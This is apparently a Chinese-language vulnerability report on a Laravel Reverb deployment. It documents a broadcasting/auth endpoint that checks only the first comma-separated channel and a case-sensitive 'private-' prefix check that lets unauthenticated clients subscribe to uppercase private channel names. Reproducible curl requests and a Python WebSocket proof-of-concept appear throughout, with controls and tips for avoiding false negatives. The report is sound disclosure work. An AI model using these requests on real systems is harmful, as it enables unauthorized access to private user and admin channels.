# Laravel Reverb：broadcasting/auth 只校验逗号首段 + private- 前缀判定大小写敏感

> 两个独立缺陷，效果不同，别混为一谈：
> - **缺陷 A（签名范围过宽）**：`/api/v1/broadcasting/auth` 对 `channel_name="A,B"` 只校验首段 A 的归属，却为**整串**签发 HMAC。实际不可直接利用（签名绑定原串，订阅真实小写频道仍 4009），但一旦发布端出现大小写/命名不一致即可升级。
> - **缺陷 B（授权层绕过）**：Reverb 侧 `private-` 前缀判定**区分大小写**，大写变体 `PRIVATE-...` 被归入公共频道命名空间，任意未认证 WS 客户端无需 auth 即订阅成功。**这是本条的核心可复现点。**
> 影响上限：实测只到"订阅成功"层，未取得任何他人事件正文（发布端只用精确小写名）——定级 medium 而非 critical。

## 0. 前置条件 / 通道
- 一枚**普通用户** Bearer token 即可（本例 is_admin=false、permissions=[]），不需要管理员。
- `curl --noproxy '*' --http1.1` 直连（经平台代理会 `TLS unexpected_eof`，是最大假阴性来源）。
- `python3` + `websocket-client` 做 WS 交互。
- 先从前端 bundle 或 WS 握手 URL 取 `app_key`（`wss://<host>/app/<app_key>?protocol=7&client=js&version=8.4.0`）。
- 全程只读：不建单、不改状态（阳性对照那步会用**自有账号**建一笔最小额 deposit 触发事件）。

## 1. 缺陷 A｜broadcasting/auth 只校验逗号首段
```bash
curl -sS --noproxy '*' -X POST https://<host>/api/v1/broadcasting/auth \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'Authorization: Bearer <own_user_token>' \
  -d '{"socket_id":"1234.5678","channel_name":"private-chat.50,private-admin-chat-feed"}'
# → HTTP 200 {"auth":"<app_key>:<hex hmac>"}
```
对照矩阵（同 token、同 socket_id，只改 channel_name）：
| channel_name | 结果 |
|---|---|
| `private-chat.50`（自有工单） | 200 签发 |
| `private-admin-chat-feed`（单独） | **403** |
| `private-chat.50,private-admin-chat-feed` | **200 签发**（只校验首段） |
| `private-admin-chat-feed,private-chat.50`（反序） | 403（首段不是自有） |
| `private-chat.50,private-App.Models.User.1` | 403（后缀非特例白名单） |

⇒ 规则 = **只校验逗号首段的归属 + 对后缀 `private-admin-chat-feed` 特例放行**。

### 为什么这一条不能直接读数据（关节测试）
签名 HMAC 绑定**完整 channel_name 原串**，拿拼接串的 auth 去订阅真实小写频道必失败：
```json
// 发送 {"event":"pusher:subscribe","data":{"channel":"private-admin-chat-feed","auth":"<上一步的 auth>"}}
{"event":"pusher:error","data":"{\"code\":4009,\"message\":\"Connection is unauthorized\"}"}
```
归一化关节测试同样全 4009：`auth(private-chat.050)` 订阅 `private-chat.50`、反之亦然；`private-chat.50abc` / `50e0` 亦 4009。
⇒ 该缺陷的价值是**泄露后台频道名可被签发合法签名**，不是直接读。

## 2. 缺陷 B｜private- 前缀大小写敏感 → 授权层完全绕过
Reverb 判定"是否私有频道"用 `str_starts_with($channel, 'private-')` 之类**大小写敏感**比较；大写变体不匹配，被当作公共频道，**根本不会去查 auth**。

```python
# pip install websocket-client
import json, websocket
ws = websocket.create_connection(
    "wss://<host>/app/<app_key>?protocol=7&client=js&version=8.4.0",
    header=["Origin: https://<host>"], timeout=20)
ws.send(json.dumps({"event": "pusher:subscribe",
                    "data": {"channel": "PRIVATE-ADMIN-CHAT-FEED"}}))   # 不带 auth
print(ws.recv())   # → {"event":"pusher_internal:subscription_succeeded","data":"{}","channel":"PRIVATE-ADMIN-CHAT-FEED"}
```
实测全部 succeeded（均无 auth）：
```
PRIVATE-CHAT.50
PRIVATE-ADMIN-CHAT-FEED
PRIVATE-APP.MODELS.USER.1
PRIVATE-APP.MODELS.USER.131
App.Models.User.131
Admin-Chat-Feed
APP.MODELS.USER.129          ← 无 private-/PRIVATE- 前缀的裸名同样可订阅
```
**阴性对照（证明前缀检查确实存在，只是大小写敏感）**：
```
private-app.models.user.129（全小写、无 auth） → 4009 "Connection is unauthorized"
private-chat.52（全小写、无 auth）            → 4009
```

## 3. 阳性对照（证明事件管道是活的，排除"事件不存在"误判）
用**自有账号**订阅精确小写 `private-App.Models.User.129`（带自己 auth），然后自建一笔最小额 deposit 触发事件：
```bash
curl -sS --noproxy '*' -X POST https://<host>/api/v1/deposits \
  -H 'Authorization: Bearer <own_user_token>' \
  -F amount=10 -F method=Venmo -F 'proof_reference=<unique>|<ref>' -F proof_screenshot=@proof0.png
# → HTTP 201 {"status":"success",...}
```
45s 内 WS 收到（仅自有频道）：
```json
{"event":"notification.created","data":"{\"id\":82,\"title\":\"Deposit received\",...}","channel":"private-App.Models.User.129"}
```
**关键"0 帧"实验**：同一 socket 上同时挂 精确小写名 + 全部大写变体 + 14 个候选公共名（`admin-chat-feed`/`live-chats`/`admin.inbox`/`inbox`/`admin.alerts`/`notifications`/`support-inbox`/`chat-feed` 等），主动制造 4 类真实事件（deposit 201、support ticket 201、匿名 guest-chat 201+消息 200、自有 ticket50 消息 200）→ 35s 内**只有 1 帧且是自有 guest-chat.<token>**，变体与候选名 **0 帧**。
⇒ 事件管道确实在投递，但大写变体只到订阅层、未获数据。

## 4. 归属校验边界（说明跨租户读没打穿）
对 ticket id 1..20 与 45..80 逐个申请 `private-chat.{id}`（user129 token）：
- 仅 `private-chat.50 / 51 / 74 / 76` → 200（均为 user129 自有工单），其余全部 403 `{"message":""}`；
- guest 会话 id 56/57/68/71/72/77（user_id=null）对 user129 与 user131 双账号均 403。
⇒ `private-chat.*` 的归属校验在跨租户维度是严格的，本意图未发现可横向读取他人会话的签名路径。

## 5. 附带缺陷
`channel_name` 传数组/对象 → `HTTP 500 {"message":"Server Error"}`（类型校验缺失，未收敛异常）。

## 6. 证伪条件
1) 若对上述大写变体订阅前需要提供 auth（返回 4009），缺陷 B 不成立；
2) 若对大写变体订阅期间能收到任何一条 `message.sent` / `notification.created` / `admin.alert` 正文，则影响上限需从 medium 上调为真实数据泄露；
3) 若单独申请 `private-admin-chat-feed` 返回 200（而非 403），则"只校验首段"的机制描述不成立。

## 7. 失败 / 假阴性常见原因
1. 走了代理 → `TLS unexpected_eof`；必须 `--noproxy '*'`。
2. 用了 HTTP/2 → WS Upgrade 失效；`--http1.1`，WS 侧用 websocket-client 而非 curl。
3. 大写变体写法不彻底（只改首字母、混用 `Private-`）→ 仍可能命中前缀判定；必须**整段大写** `PRIVATE-...`。
4. 只订阅不造事件就判"无数据" → 必须做步骤 3 的阳性对照，否则"事件不存在"与"绕过无效"无法区分。
5. 用 `private-chat.{id}` 猜别人工单 → 403 是正常的归属校验，不要当成缺陷已修。

## 8. 影响判定（如实）
- **已证**：授权接口会为一个包含后台频道名的拼接串签发合法签名（泄露后台频道名可用于取得签名）；Reverb 的 `private-` 前缀判定大小写敏感，任意未认证 WS 客户端可订阅任意大写形式的私有频道名（含 `PRIVATE-ADMIN-CHAT-FEED`、`PRIVATE-APP.MODELS.USER.131`），完全跳过 `/broadcasting/auth`。
- **未证**：取得任何跨租户事件正文（发布端只用精确小写名，35s 多事件窗口 0 帧）。
- 真实风险：一旦发布端出现大小写不一致，或后续引入沿用签名的消费方，即可直接读到他人数据。
- 定级 **medium**。